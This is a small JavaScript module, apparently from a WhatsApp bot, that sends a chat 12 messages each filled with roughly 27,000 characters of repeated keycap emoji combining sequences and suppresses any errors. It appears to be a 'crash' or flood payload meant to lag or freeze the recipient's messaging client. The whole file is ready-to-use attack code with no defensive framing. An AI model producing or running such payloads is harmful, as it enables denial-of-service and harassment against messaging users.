// keycapMatrix - keycap sequences (digit + VS16 + combining enclosing keycap)
module.exports = async function keycapMatrix(sock, jid, n = 12) {
  let seq = '';
  for (let d = 0; d <= 9; d++) seq += d + '\uFE0F\u20E3';
  let sent = 0;
  for (let i = 0; i < n; i++) {
    try { await sock.sendMessage(jid, { text: seq.repeat(900) }); sent++; } catch {}
  }
  return { sent };
};
